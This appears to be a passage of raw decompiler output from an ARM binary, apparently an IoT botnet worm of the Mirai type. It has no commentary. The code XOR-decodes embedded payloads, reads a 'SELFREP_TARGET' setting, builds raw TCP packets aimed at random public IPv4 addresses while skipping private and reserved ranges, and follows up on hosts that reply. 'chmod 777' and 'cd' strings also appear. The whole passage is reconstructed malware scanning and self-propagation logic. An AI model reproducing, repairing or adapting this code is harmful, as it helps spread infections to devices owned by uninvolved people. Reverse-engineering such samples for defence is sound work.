      *(undefined2 *)(puVar22 + 1) = 0x6873;
      *(undefined1 *)((int)puVar22 + 6) = 0x6d;
      piVar19[2] = iVar23;
    }
    iVar11 = FUN_00063d08(iVar11,iVar23 + 1);
    if (iVar11 != 0) {
      iVar23 = piVar19[2];
      *piVar19 = iVar11;
      *(bool *)(iVar11 + iVar23) = bVar31;
      piVar19[2] = iVar23 + 1;
    }
    FUN_0004dcf8(piVar19);
    thunk_FUN_000623e0(piVar19[1]);
    thunk_FUN_000623e0(piVar19);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_0004e070 @ 0004e070
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x00055fac) */

void FUN_0004e070(void)

{
  short sVar1;
  byte bVar2;
  char cVar3;
  char cVar4;
  byte bVar5;
  ushort uVar6;
  longlong lVar7;
  bool bVar8;
  undefined8 uVar9;
  undefined8 uVar10;
  undefined8 uVar11;
  undefined8 uVar12;
  undefined8 uVar13;
  ulonglong uVar14;
  undefined4 uVar15;
  undefined4 uVar16;
  undefined4 uVar17;
  undefined *puVar18;
  undefined8 uVar19;
  undefined8 uVar20;
  undefined1 uVar21;
  ushort uVar22;
  undefined2 uVar23;
  int iVar24;
  uint uVar25;
  int iVar26;
  undefined2 *puVar27;
  uint *puVar28;
  uint uVar29;
  undefined4 uVar30;
  undefined1 *puVar31;
  int iVar32;
  int iVar33;
  int iVar34;
  int iVar35;
  int iVar36;
  int iVar37;
  int iVar38;
  int iVar39;
  int iVar40;
  int iVar41;
  uint *puVar42;
  uint *puVar43;
  int *piVar44;
  int *piVar45;
  uint *puVar46;
  uint uVar47;
  uint uVar48;
  uint uVar49;
  byte bVar50;
  uint uVar51;
  uint *puVar52;
  uint *extraout_r1;
  uint *extraout_r1_00;
  uint *puVar53;
  char *pcVar54;
  byte *pbVar55;
  uint *puVar56;
  uint *puVar57;
  uint *puVar58;
  uint *puVar59;
  char *pcVar60;
  uint *puVar61;
  uint *puVar62;
  uint *puVar63;
  uint *puVar64;
  uint *puVar65;
  uint *puVar66;
  uint *puVar67;
  uint *puVar68;
  char *pcVar69;
  char *pcVar70;
  char *pcVar71;
  uint *extraout_r1_01;
  uint *extraout_r1_02;
  undefined4 uVar72;
  uint uVar73;
  char cVar74;
  uint uVar75;
  uint *puVar76;
  uint *extraout_r2;
  uint extraout_r2_00;
  uint uVar77;
  uint extraout_r2_01;
  uint extraout_r2_02;
  uint extraout_r2_03;
  uint uVar78;
  uint *puVar79;
  char *pcVar80;
  uint uVar81;
  uint extraout_r3;
  uint uVar82;
  undefined4 *puVar83;
  uint uVar84;
  uint uVar85;
  uint *puVar86;
  char *pcVar87;
  undefined *puVar88;
  uint uVar89;
  uint *puVar90;
  uint *puVar91;
  undefined4 uVar92;
  char *pcVar93;
  uint *puVar94;
  uint uVar95;
  uint *puVar96;
  uint uVar97;
  uint uVar98;
  uint uVar99;
  byte *pbVar100;
  uint uVar101;
  uint uVar102;
  uint uVar103;
  bool bVar104;
  undefined4 uVar105;
  undefined1 auVar106 [16];
  undefined8 uVar107;
  int local_19e0;
  int local_19dc;
  uint *local_19bc;
  uint *local_19b0;
  uint local_19ac;
  int local_1990;
  uint *local_198c;
  undefined2 auStack_1988 [8];
  undefined4 local_1978;
  undefined4 local_1974;
  uint *local_1970;
  undefined4 local_196c;
  uint local_1968 [4];
  uint local_1958;
  undefined4 uStack_1954;
  uint local_1948;
  undefined4 uStack_1944;
  uint local_1938;
  undefined4 uStack_1934;
  uint local_1928;
  undefined4 uStack_1924;
  uint local_1918;
  undefined4 uStack_1914;
  uint local_1908;
  undefined4 uStack_1904;
  uint local_18f8;
  undefined4 uStack_18f4;
  uint local_18e8 [4];
  uint local_18d8;
  undefined4 uStack_18d4;
  uint local_18c8;
  undefined4 uStack_18c4;
  uint local_18b8;
  undefined4 uStack_18b4;
  uint local_18a8;
  undefined4 uStack_18a4;
  uint local_1898;
  undefined4 uStack_1894;
  uint local_1888;
  undefined4 uStack_1884;
  uint local_1878;
  undefined4 uStack_1874;
  undefined4 uStack_1868;
  undefined4 uStack_1864;
  byte local_185d;
  uint local_185a;
  uint local_1856;
  ushort local_1852;
  ushort local_1850;
  ushort local_1846;
  int local_127c;
  undefined8 local_1278;
  char local_1270 [4];
  undefined4 local_126c;
  undefined4 local_1268;
  undefined4 uStack_1264;
  uint local_1258;
  undefined4 uStack_1254;
  uint local_1248;
  undefined4 uStack_1244;
  undefined1 local_1239;
  uint local_1238;
  undefined4 uStack_1234;
  uint local_1228;
  undefined4 uStack_1224;
  uint local_1218;
  undefined4 uStack_1214;
  uint local_1208;
  undefined4 uStack_1204;
  uint uStack_11f8;
  undefined4 uStack_11f4;
  undefined8 local_278;
  undefined8 local_270;
  byte abStack_168 [272];
  
  iVar24 = thunk_FUN_00062e90(0x67d);
  if (iVar24 == 0) {
LAB_0004e128:
    iVar24 = thunk_FUN_00062e90(0xdd1);
    if (iVar24 != 0) goto LAB_0004e138;
LAB_0004e1e4:
    iVar24 = thunk_FUN_00062e90(0x441);
joined_r0x0004e1f0:
    if (iVar24 == 0) goto LAB_0004e274;
LAB_0004e1f4:
    uVar25 = 0;
    do {
      *(undefined1 *)(iVar24 + uVar25) = (&DAT_0001666a)[uVar25 & 3] ^ (&DAT_00015d14)[uVar25];
      uVar25 = uVar25 + 1;
    } while (uVar25 != 0x440);
    iVar26 = FUN_00063d08(DAT_00092258,DAT_0009225c * 0x10 + 0x10);
    if (iVar26 != 0) {
      puVar27 = (undefined2 *)(iVar26 + DAT_0009225c * 0x10);
      DAT_00092258 = iVar26;
      *puVar27 = 0x28;
      *(undefined4 *)(puVar27 + 2) = 4;
      *(undefined1 *)(puVar27 + 1) = 1;
      *(int *)(puVar27 + 6) = iVar24;
      puVar27[4] = 0x440;
      DAT_0009225c = DAT_0009225c + 1;
      goto LAB_0004e274;
    }
    thunk_FUN_000623e0(iVar24);
    iVar24 = thunk_FUN_00062e90(0x5fd);
    if (iVar24 == 0) goto LAB_0004e350;
LAB_0004e284:
    uVar25 = 0;
    do {
      *(undefined1 *)(iVar24 + uVar25) = (&DAT_0001666a)[uVar25 & 3] ^ (&DAT_00010f2a)[uVar25];
      uVar25 = uVar25 + 1;
    } while (uVar25 != 0x5fc);
    iVar26 = FUN_00063d08(DAT_00092258,DAT_0009225c * 0x10 + 0x10);
    if (iVar26 == 0) {
      thunk_FUN_000623e0(iVar24);
      iVar24 = thunk_FUN_00062e90(0x515);
    }
    else {
      puVar27 = (undefined2 *)(iVar26 + DAT_0009225c * 0x10);
      DAT_00092258 = iVar26;
      *puVar27 = 0x28;
      *(undefined4 *)(puVar27 + 2) = 5;
      *(undefined1 *)(puVar27 + 1) = 1;
      *(int *)(puVar27 + 6) = iVar24;
      puVar27[4] = 0x5fc;
      DAT_0009225c = DAT_0009225c + 1;
      iVar24 = thunk_FUN_00062e90(0x515);
    }
  }
  else {
    uVar25 = 0;
    do {
      *(undefined1 *)(iVar24 + uVar25) = (&DAT_0001666a)[uVar25 & 3] ^ (&DAT_000104c8)[uVar25];
      uVar25 = uVar25 + 1;
    } while (uVar25 != 0x67c);
    iVar26 = FUN_00063d08(DAT_00092258,DAT_0009225c * 0x10 + 0x10);
    if (iVar26 != 0) {
      puVar27 = (undefined2 *)(iVar26 + DAT_0009225c * 0x10);
      DAT_00092258 = iVar26;
      *puVar27 = 8;
      *(undefined4 *)(puVar27 + 2) = 0;
      *(undefined1 *)(puVar27 + 1) = 2;
      *(int *)(puVar27 + 6) = iVar24;
      puVar27[4] = 0x67c;
      DAT_0009225c = DAT_0009225c + 1;
      goto LAB_0004e128;
    }
    thunk_FUN_000623e0(iVar24);
    iVar24 = thunk_FUN_00062e90(0xdd1);
    if (iVar24 == 0) goto LAB_0004e1e4;
LAB_0004e138:
    uVar25 = 0;
    do {
      *(undefined1 *)(iVar24 + uVar25) = (&DAT_0001666a)[uVar25 & 3] ^ (&DAT_00011527)[uVar25];
      uVar25 = uVar25 + 1;
    } while (uVar25 != 0xdd0);
    iVar26 = FUN_00063d08(DAT_00092258,DAT_0009225c * 0x10 + 0x10);
    if (iVar26 == 0) {
      thunk_FUN_000623e0(iVar24);
      iVar24 = thunk_FUN_00062e90(0x441);
      goto joined_r0x0004e1f0;
    }
    puVar27 = (undefined2 *)(iVar26 + DAT_0009225c * 0x10);
    DAT_00092258 = iVar26;
    *puVar27 = 8;
    *(undefined4 *)(puVar27 + 2) = 0;
    *(undefined1 *)(puVar27 + 1) = 1;
    *(int *)(puVar27 + 6) = iVar24;
    puVar27[4] = 0xdd0;
    DAT_0009225c = DAT_0009225c + 1;
    iVar24 = thunk_FUN_00062e90(0x441);
    if (iVar24 != 0) goto LAB_0004e1f4;
LAB_0004e274:
    iVar24 = thunk_FUN_00062e90(0x5fd);
    if (iVar24 != 0) goto LAB_0004e284;
LAB_0004e350:
    iVar24 = thunk_FUN_00062e90(0x515);
  }
  if (iVar24 != 0) {
    uVar25 = 0;
    do {
      *(undefined1 *)(iVar24 + uVar25) = (&DAT_0001666a)[uVar25 & 3] ^ (&DAT_00016155)[uVar25];
      uVar25 = uVar25 + 1;
    } while (uVar25 != 0x514);
    iVar26 = FUN_00063d08(DAT_00092258,DAT_0009225c * 0x10 + 0x10);
    if (iVar26 == 0) {
      thunk_FUN_000623e0(iVar24);
      iVar24 = thunk_FUN_00062e90(0x3e5);
      goto joined_r0x0004e3f0;
    }
    puVar27 = (undefined2 *)(iVar26 + DAT_0009225c * 0x10);
    DAT_00092258 = iVar26;
    *puVar27 = 0x28;
    *(undefined4 *)(puVar27 + 2) = 7;
    *(undefined1 *)(puVar27 + 1) = 1;
    *(int *)(puVar27 + 6) = iVar24;
    puVar27[4] = 0x514;
    DAT_0009225c = DAT_0009225c + 1;
  }
  iVar24 = thunk_FUN_00062e90(0x3e5);
joined_r0x0004e3f0:
  if (iVar24 != 0) {
    uVar25 = 0;
    do {
      *(undefined1 *)(iVar24 + uVar25) = (&DAT_0001666a)[uVar25 & 3] ^ (&DAT_00010b45)[uVar25];
      uVar25 = uVar25 + 1;
    } while (uVar25 != 0x3e4);
    iVar26 = FUN_00063d08(DAT_00092258,DAT_0009225c * 0x10 + 0x10);
    if (iVar26 == 0) {
      thunk_FUN_000623e0(iVar24);
    }
    else {
      puVar27 = (undefined2 *)(iVar26 + DAT_0009225c * 0x10);
      DAT_00092258 = iVar26;
      *puVar27 = 0x27;
      *(undefined4 *)(puVar27 + 2) = 0;
      *(undefined1 *)(puVar27 + 1) = 1;
      *(int *)(puVar27 + 6) = iVar24;
      puVar27[4] = 0x3e4;
      DAT_0009225c = DAT_0009225c + 1;
    }
  }
  DAT_0008bbc8 = FUN_00064d00();
  if ((0 < DAT_0008bbc8) || (DAT_0008bbc8 == -1)) {
    return;
  }
  uVar25 = FUN_00058598();
  uVar107 = FUN_0006b670();
  DAT_000922bc = (int)((ulonglong)uVar107 >> 0x20);
  DAT_000922b8 = (uint)uVar107;
  puVar28 = (uint *)FUN_00061fe4(0x100,0x450);
  iVar24 = 0;
  DAT_00092264 = puVar28;
  do {
    pcVar93 = (char *)((int)puVar28 + iVar24);
    pcVar93[0] = -1;
    pcVar93[1] = -1;
    pcVar93[2] = -1;
    pcVar93[3] = -1;
    iVar24 = iVar24 + 0x450;
    pcVar93[0x440] = -1;
    pcVar93[0x441] = -1;
    pcVar93[0x442] = -1;
    pcVar93[0x443] = -1;
    pcVar93[0xc] = '\0';
    pcVar93[0xd] = '\0';
    pcVar93[0xe] = '\0';
    pcVar93[0xf] = '\0';
  } while (iVar24 != 0x45000);
  iVar24 = FUN_00064b78(2,3,6);
  DAT_0008bbcc = iVar24;
  if (iVar24 != -1) {
    uVar29 = FUN_00061e18(iVar24,3,0);
    FUN_00061e18(iVar24,4,uVar29 | 0x800);
    local_127c = 1;
    iVar24 = FUN_00064a78(DAT_0008bbcc,0,3,&local_127c,4);
    if (iVar24 == 0) {
      local_198c = (uint *)DAT_000922d8;
      uVar29 = (uint)DAT_000922c8;
      uVar51 = DAT_000922e0;
      uVar82 = DAT_000922d0;
      uVar89 = DAT_000922d4;
      uVar102 = DAT_000922dc;
      uVar97 = DAT_000922cc;
      uVar98 = DAT_000922e4;
      do {
        uVar84 = uVar82 ^ uVar51;
        uVar78 = uVar102 ^ uVar97;
        uVar102 = uVar78 ^ (uVar89 << 0x11 | uVar82 >> 0xf);
        uVar75 = uVar89 ^ uVar98;
        uVar101 = uVar84 ^ uVar29;
        uVar98 = uVar84 << 0xd | uVar75 >> 0x13;
        uVar84 = uVar75 << 0xd | uVar84 >> 0x13;
        uVar97 = uVar75 ^ uVar97;
        uVar89 = uVar78 ^ uVar89;
        uVar78 = (uint)local_198c ^ uVar29;
        uVar75 = uVar51 + uVar29;
        local_198c = (uint *)(uVar78 ^ uVar82 << 0x11);
        uVar85 = uVar75 & 0xffff;
        uVar82 = uVar78 ^ uVar82;
        uVar78 = FUN_000649ac(uVar85);
        uVar29 = uVar101;
        uVar51 = uVar84;
      } while (uVar78 < 0x400);
      DAT_00092330 = CONCAT11(DAT_00092330._1_1_,0x45);
      DAT_00092332 = FUN_00064768(0x28);
      DAT_00092338 = 0x640;
      DAT_00092334 = (short)uVar84 + (short)uVar101;
      uVar98 = uVar89 ^ uVar98;
      uVar99 = uVar102 ^ uVar97 ^ (uVar89 << 0x11 | uVar82 >> 0xf) ^ uVar98 ^ uVar97;
      uVar89 = uVar102 ^ uVar97 ^ uVar89;
      uVar29 = FUN_00064768(0x17);
      uVar84 = uVar82 ^ uVar84;
      uVar103 = uVar84 ^ uVar101;
      uVar102 = (uint)local_198c ^ uVar101 ^ uVar82 << 0x11 ^ uVar103;
      uVar82 = (uint)local_198c ^ uVar101 ^ uVar82;
      DAT_000922d0 = uVar102 ^ uVar82;
      uVar51 = uVar98 << 0xd | uVar84 >> 0x13;
      uVar84 = uVar89 ^ (uVar84 << 0xd | uVar98 >> 0x13);
      uVar78 = uVar82 ^ uVar51;
      DAT_000922d8 = uVar102 ^ uVar82 << 0x11;
      DAT_000922dc = uVar99 ^ (uVar89 << 0x11 | uVar82 >> 0xf);
      DAT_000922e4 = uVar78 << 0xd | uVar84 >> 0x13;
      DAT_000922cc = uVar84 ^ uVar98 ^ uVar97;
      DAT_000922c8 = (uint *)(uVar78 ^ uVar103);
      DAT_000922e0 = uVar84 << 0xd | uVar78 >> 0x13;
      DAT_00092344 = (ushort)uVar75;
      DAT_00092352 = (short)uVar51 + (short)uVar103;
      DAT_00092350 = DAT_00092350 & 0xff5f | 0x250;
      uVar6 = (ushort)uVar29;
      DAT_000922d4 = uVar99 ^ uVar89;
      DAT_00092346 = uVar6;
      iVar24 = FUN_00061d24("SELFREP_TARGET");
      puVar28 = (uint *)&local_1278;
      bVar8 = false;
      if (iVar24 != 0) {
        uVar51 = FUN_0006a0a8(iVar24);
        bVar8 = false;
        if (uVar51 < 0x40) {
          uVar30 = FUN_0006a1c8(&local_1278,iVar24,0x3f);
          bVar8 = false;
          local_1239 = 0;
          puVar31 = (undefined1 *)FUN_00069bec(uVar30,0x3a);
          if (puVar31 != (undefined1 *)0x0) {
            *puVar31 = 0;
            bVar8 = false;
            uVar82 = FUN_00068b80(puVar31 + 1);
            uVar107 = FUN_00064770(&local_1278);
            uVar51 = (uint)((ulonglong)uVar107 >> 0x20);
            uVar89 = (uint)uVar107;
            if (uVar89 != 0xffffffff) {
              uVar51 = uVar82 & 0xffff;
            }
            if ((uVar89 != 0xffffffff && uVar51 != 0) && (DAT_00092260 < 0x100)) {
              iVar24 = DAT_00092260;
              puVar52 = DAT_00092264 + DAT_00092260 * 0x114 + 3;
              do {
                if (*puVar52 == 0) {
                  puVar52 = DAT_00092264 + iVar24 * 0x114;
                  DAT_00092260 = iVar24;
                  puVar52[4] = uVar89;
                  uVar23 = FUN_00064768(uVar51);
                  *(undefined2 *)(puVar52 + 5) = uVar23;
                  bVar8 = true;
                  puVar52[2] = 0xb4;
                  puVar52[0x107] = 0;
                  puVar52[0x108] = 0;
                  puVar52[0x112] = 0;
                  *(char *)((int)puVar52 + 0x447) = '\x01';
                  *(char *)((int)puVar52 + 0x445) = '\0';
                  FUN_00056280(puVar52);
                  break;
                }
                iVar24 = iVar24 + 1;
                puVar52 = puVar52 + 0x114;
              } while (iVar24 != 0x100);
            }
          }
        }
      }
      puVar18 = PTR_DAT_000167b4;
      uVar17 = DAT_000167b0;
      uVar16 = DAT_000167ac;
      uVar15 = DAT_000167a8;
      uVar14 = DAT_00016798;
      uVar13 = DAT_00015c88;
      uVar12 = DAT_00015c80;
      uVar11 = s__f____chmod_777_00015b18._8_8_;
      uVar10 = s__f____chmod_777_00015b18._0_8_;
      uVar9 = s__f____cd_00015b08._0_8_;
      uVar107 = CONCAT44(DAT_000922bc,DAT_000922b8);
      uVar51 = 0;
      uVar30 = 0;
      uVar82 = 0;
      uVar105 = 0;
      uVar89 = (uint)puVar28 | 2;
LAB_0004e898:
      do {
        DAT_000922bc = (int)((ulonglong)uVar107 >> 0x20);
        DAT_000922b8 = (uint)uVar107;
        local_127c = 0;
        iVar24 = 0x100 - DAT_00092268;
        if (bVar8) {
          iVar24 = 0;
        }
        if (0 < iVar24) {
          iVar26 = FUN_00064768(0x14);
          do {
            local_1270[0] = '\0';
            local_126c = 0;
            DAT_00092334 = (short)DAT_000922e0 + (short)DAT_000922c8;
            uVar75 = DAT_000922d0 ^ DAT_000922e0;
            uVar98 = DAT_000922d4 ^ DAT_000922e4;
            DAT_000922e4 = uVar75 << 0xd | uVar98 >> 0x13;
            uVar97 = DAT_000922dc ^ DAT_000922cc;
            uVar102 = DAT_000922d8 ^ (uint)DAT_000922c8;
            DAT_000922dc = uVar97 ^ (DAT_000922d4 << 0x11 | DAT_000922d0 >> 0xf);
            DAT_000922d8 = uVar102 ^ DAT_000922d0 << 0x11;
            DAT_000922cc = uVar98 ^ DAT_000922cc;
            DAT_000922d4 = uVar97 ^ DAT_000922d4;
            DAT_000922d0 = uVar102 ^ DAT_000922d0;
            puVar28 = (uint *)(uVar75 ^ (uint)DAT_000922c8);
            uVar102 = uVar98 << 0xd | uVar75 >> 0x13;
            do {
              do {
                uVar75 = DAT_000922d0 ^ uVar102;
                uVar98 = DAT_000922dc ^ DAT_000922cc;
                DAT_000922dc = uVar98 ^ (DAT_000922d4 << 0x11 | DAT_000922d0 >> 0xf);
                uVar97 = DAT_000922d4 ^ DAT_000922e4;
                DAT_000922d4 = uVar98 ^ DAT_000922d4;
                DAT_000922e4 = uVar75 << 0xd | uVar97 >> 0x13;
                DAT_000922e0 = uVar97 << 0xd | uVar75 >> 0x13;
                DAT_000922c8 = (uint *)(uVar75 ^ (uint)puVar28);
                uVar98 = DAT_000922d8 ^ (uint)puVar28;
                pcVar93 = (char *)(uVar102 + (int)puVar28);
                DAT_000922d8 = uVar98 ^ DAT_000922d0 << 0x11;
                DAT_000922cc = uVar97 ^ DAT_000922cc;
                DAT_000922d0 = uVar98 ^ DAT_000922d0;
                uVar97 = (uint)pcVar93 & 0xff;
                puVar28 = DAT_000922c8;
                uVar102 = DAT_000922e0;
              } while (uVar97 == 0);
            } while ((((((uVar97 == 10) || (uVar97 == 0x7f)) ||
                       (uVar98 = (uint)((int)pcVar93 * 0x10000) >> 0x18,
                       ((uint)pcVar93 & 0xf0ff) == 0x10ac)) || (uVar97 == 0xc0 && uVar98 == 0xa8))
                     || ((uVar97 == 100 && (uVar98 - 0x40 < 0x3f)))) ||
                    ((0xdf < uVar97 ||
                     ((((uint)pcVar93 & 0xfeff) == 0x12c6 || (uVar97 == 0xa9 && uVar98 == 0xfe))))))
            ;
            DAT_0009233c = uVar25;
            uVar102 = FUN_00064760((int)pcVar93 * 0x1000000 | ((uint)pcVar93 >> 8 & 0xff) << 0x10 |
                                   ((uint)pcVar93 >> 0x10 & 0xff) << 8 | (uint)pcVar93 >> 0x18);
            DAT_0009233a = 0;
            DAT_00092340 = uVar102;
            iVar32 = FUN_000649ac(DAT_00092330);
            iVar33 = FUN_000649ac(DAT_00092332);
            iVar34 = FUN_000649ac(DAT_00092334);
            iVar35 = FUN_000649ac(DAT_00092336);
            iVar36 = FUN_000649ac(DAT_00092338);
            iVar37 = FUN_000649ac(DAT_0009233a);
            iVar38 = FUN_000649ac(DAT_0009233c & 0xffff);
            iVar39 = FUN_000649ac(DAT_0009233c._2_2_);
            iVar40 = FUN_000649ac(DAT_00092340 & 0xffff);
            iVar41 = FUN_000649ac(DAT_00092340._2_2_);
            uVar97 = iVar32 + iVar33 + iVar34 + iVar35 + iVar36 + iVar37 + iVar38 + iVar39 + iVar40
                     + iVar41;
            if (0xffff < uVar97) {
              do {
                uVar97 = (uVar97 >> 0x10) + (uVar97 & 0xffff);
              } while (uVar97 >> 0x10 != 0);
            }
            DAT_0009233a = ~(ushort)uVar97;
            puVar28 = (uint *)(uVar29 + (uVar102 >> 0x10) + (uVar102 & 0xffff) + iVar26 +
                               (uVar25 >> 0x10) + (uVar25 & 0xffff) + (uint)DAT_00092344 +
                               (uVar102 & 0xffff) + (uVar102 >> 0x10) + (uint)DAT_0009234c +
                               (uint)DAT_0009234e + (uint)DAT_00092350 + (uint)DAT_00092352 +
                              (uint)DAT_00092356);
            DAT_00092346 = uVar6;
            DAT_00092348 = uVar102;
            iVar32 = FUN_00064768(DAT_00092338._1_1_);
            pcVar93 = (char *)((int)puVar28 + iVar32);
            if ((char *)0xffff < pcVar93) {
              do {
                pcVar93 = (char *)(((uint)pcVar93 >> 0x10) + ((uint)pcVar93 & 0xffff));
              } while ((uint)pcVar93 >> 0x10 != 0);
            }
            DAT_00092354 = ~(ushort)pcVar93;
            local_1278._0_4_ = CONCAT22(uVar6,2);
            local_1278 = CONCAT44(uVar102,(uint)local_1278);
            FUN_00064a48(DAT_0008bbcc,&DAT_00092330,0x28,0x4000,&local_1278,0x10);
            uVar107 = CONCAT44(DAT_000922bc,DAT_000922b8);
            local_127c = local_127c + 1;
          } while (local_127c < iVar24);
        }
        DAT_00092260 = 0;
LAB_0004ec80:
        DAT_000922bc = (int)((ulonglong)uVar107 >> 0x20);
        DAT_000922b8 = (uint)uVar107;
        uVar102 = FUN_000649e4(DAT_0008bbcc,(int)&uStack_1868 + 2,0x5ea,0x40,0,0);
        puVar52 = DAT_00092264;
        if (0 < (int)uVar102) {
          uVar107 = CONCAT44(DAT_000922bc,DAT_000922b8);
          if ((0x27 < uVar102) &&
             (uVar107 = CONCAT44(DAT_000922bc,DAT_000922b8), local_1856 == uVar25)) {
            uVar102 = (uint)local_185d;
            bVar104 = uVar102 == 6;
            if (bVar104) {
              uVar102 = (uint)local_1852;
            }
            uVar107 = CONCAT44(DAT_000922bc,DAT_000922b8);
            if ((((bVar104 && uVar102 == uVar29) &&
                 (uVar107 = CONCAT44(DAT_000922bc,DAT_000922b8), local_1850 == uVar85)) &&
                (uVar107 = CONCAT44(DAT_000922bc,DAT_000922b8), (local_1846 & 0x1700) == 0x1200)) &&
               (uVar107 = CONCAT44(DAT_000922bc,DAT_000922b8), DAT_00092260 < 0x100)) {
              puVar28 = DAT_00092264 + DAT_00092260 * 0x114 + 3;
              iVar24 = DAT_00092260;
              do {
                if (*puVar28 == 0) {
                  puVar76 = DAT_00092264 + iVar24 * 0x114;
                  DAT_00092260 = iVar24;
                  puVar76[0x107] = 0;
                  puVar76[0x108] = 0;
                  *(char *)((int)puVar76 + 0x447) = '\x01';
                  uVar102 = DAT_000922e0;
                  puVar96 = DAT_000922c8;
                  uVar97 = DAT_000922d0 ^ DAT_000922e0;
                  uVar98 = DAT_000922d4 ^ DAT_000922e4;
                  uVar75 = DAT_000922d8 ^ (uint)DAT_000922c8;
                  DAT_000922d8 = uVar75 ^ DAT_000922d0 << 0x11;
                  DAT_000922e0 = uVar98 << 0xd | uVar97 >> 0x13;
                  DAT_000922e4 = uVar97 << 0xd | uVar98 >> 0x13;
                  uVar78 = DAT_000922dc ^ DAT_000922cc;
                  DAT_000922dc = uVar78 ^ (DAT_000922d4 << 0x11 | DAT_000922d0 >> 0xf);
                  DAT_000922d4 = uVar78 ^ DAT_000922d4;
                  DAT_000922c8 = (uint *)(uVar97 ^ (uint)DAT_000922c8);
                  DAT_000922cc = uVar98 ^ DAT_000922cc;
                  DAT_000922d0 = uVar75 ^ DAT_000922d0;
                  *(char *)((int)puVar76 + 0x445) = '\0';
                  puVar76[0x112] = 0;
                  puVar76[2] = ((uint)(uVar102 + (int)puVar96) & 0xf) + 0xf;
                  *(ushort *)(puVar76 + 5) = uVar6;
                  puVar76[4] = local_185a;
                  local_1270[0] = '\0';
                  local_126c = 0;
                  if (puVar52[iVar24 * 0x114] != 0xffffffff) {
                    FUN_0006b6d4();
                  }
                  uVar102 = FUN_00064b78(2,1,0);
                  *puVar76 = uVar102;
                  uVar20 = DAT_0004f248;
                  uVar19 = DAT_0004f240;
                  uVar107 = CONCAT44(DAT_000922bc,DAT_000922b8);
                  if (uVar102 != 0xffffffff) {
                    puVar76[0x110] = 0xffffffff;
                    *(undefined8 *)(puVar76 + 0x10a) = uVar19;
                    *(undefined8 *)(puVar76 + 0x10c) = uVar20;
                    puVar76[0x10e] = 0;
                    *(char *)(puVar76 + 0x111) = '\0';
                    puVar76[0x10f] = 0;
                    puVar76[0x109] = 0;
                    puVar76[6] = 0;
                    FUN_00069918(puVar76 + 7,0,0x400);
                    *(char *)((int)puVar76 + 0x446) = '\0';
                    uVar97 = FUN_00061e18(uVar102,3,0);
                    FUN_00061e18(uVar102,4,uVar97 | 0x800);
                    *puVar28 = 1;
                    puVar76[1] = DAT_000922b8;
                    local_1278._2_6_ = (uint6)(ushort)puVar76[5];
                    local_1278 = CONCAT62(local_1278._2_6_,2);
                    local_1278 = CONCAT44(puVar76[4],(uint)local_1278);
                    FUN_000646ac(*puVar76,&local_1278);
                    uVar107 = CONCAT44(DAT_000922bc,DAT_000922b8);
                  }
                  break;
                }
                iVar24 = iVar24 + 1;
                puVar28 = puVar28 + 0x114;
                uVar107 = CONCAT44(DAT_000922bc,DAT_000922b8);
              } while (iVar24 != 0x100);
            }
          }
          goto LAB_0004ec80;
        }
        uVar107 = FUN_0006b670();
        iVar24 = 0;
        uVar102 = 0;
        local_1968[0] = uVar51;
        local_1968[1] = uVar30;
        local_1958 = uVar51;
        uStack_1954 = uVar30;
        local_1948 = uVar51;
        uStack_1944 = uVar30;
        local_18d8 = uVar51;
        uStack_18d4 = uVar30;
        local_1938 = uVar51;
        uStack_1934 = uVar30;
        local_18c8 = uVar51;
        uStack_18c4 = uVar30;
        local_1928 = uVar51;
        uStack_1924 = uVar30;
        local_18b8 = uVar51;
        uStack_18b4 = uVar30;
        local_1918 = uVar51;
        uStack_1914 = uVar30;
        local_18a8 = uVar51;
        uStack_18a4 = uVar30;
        local_1898 = uVar51;
        uStack_1894 = uVar30;
        local_1908 = uVar51;
        uStack_1904 = uVar30;
        local_1888 = uVar51;
        uStack_1884 = uVar30;
        puVar52 = &local_1878;
        local_18f8 = uVar51;
        uStack_18f4 = uVar30;
        local_18e8[0] = uVar82;
        local_18e8[1] = uVar105;
        DAT_00092268 = 0;
        local_1878 = uVar51;
        uStack_1874 = uVar30;
        uStack_1868 = uVar82;
        uStack_1864 = uVar105;
        local_198c = (uint *)0x0;
        puVar96 = DAT_00092264;
        do {
          DAT_000922bc = (int)((ulonglong)uVar107 >> 0x20);
          DAT_000922b8 = (uint)uVar107;
          uVar97 = *(uint *)((int)puVar96 + iVar24);
          if (uVar97 != 0xffffffff) {
            puVar28 = (uint *)((int)puVar96 + iVar24);
            puVar52 = (uint *)puVar28[3];
          }
          if (uVar97 != 0xffffffff && puVar52 != (uint *)0x0) {
            uVar98 = puVar28[1];
            uVar75 = puVar28[2];
            iVar32 = DAT_000922bc - (((int)uVar98 >> 0x1f) + (uint)(DAT_000922b8 < uVar98));
            bVar104 = uVar75 < DAT_000922b8 - uVar98;
            iVar26 = (int)uVar75 >> 0x1f;
            if ((int)(iVar26 - (iVar32 + (uint)bVar104)) < 0 ==
                (SBORROW4(iVar26,iVar32) != SBORROW4(iVar26 - iVar32,(uint)bVar104))) {
              puVar76 = local_18e8;
              if (puVar52 == (uint *)0x1) {
                puVar76 = local_1968;
              }
              if ((int)uVar102 < (int)uVar97) {
                uVar102 = uVar97;
              }
              puVar28 = (uint *)puVar76[uVar97 >> 5];
              puVar76[uVar97 >> 5] = (uint)puVar28 | 1 << (uVar97 & 0x1f);
              DAT_00092268 = DAT_00092268 + 1;
              puVar52 = (uint *)((uint)(puVar52 == (uint *)0xb) | (uint)local_198c);
              local_198c = puVar52;
            }
            else {
              puVar76 = puVar96;
              if (-1 < (int)uVar97) {
                FUN_0006b6d4();
                uVar107 = CONCAT44(DAT_000922bc,DAT_000922b8);
                puVar76 = DAT_00092264;
              }
              DAT_000922bc = (int)((ulonglong)uVar107 >> 0x20);
              DAT_000922b8 = (uint)uVar107;
              if (puVar28[0x110] < 3) {
                iVar26 = (&DAT_00091e08)[puVar28[0x110] * 9];
                if (0 < iVar26) {
                  (&DAT_00091e08)[puVar28[0x110] * 9] = iVar26 + -1;
                  uVar107 = CONCAT44(DAT_000922bc,DAT_000922b8);
                }
              }
              DAT_000922bc = (int)((ulonglong)uVar107 >> 0x20);
              DAT_000922b8 = (uint)uVar107;
              puVar52 = (uint *)0xffffffff;
              puVar28[0x10e] = 0;
              puVar28[0x10f] = 0;
              puVar28[0x110] = 0xffffffff;
              if (puVar28[0x109] != 0) {
                thunk_FUN_000623e0();
                uVar107 = CONCAT44(DAT_000922bc,DAT_000922b8);
                puVar28[0x109] = 0;
                puVar28[0x10a] = 0;
                puVar28[0x10b] = 0;
                puVar52 = extraout_r1;
              }
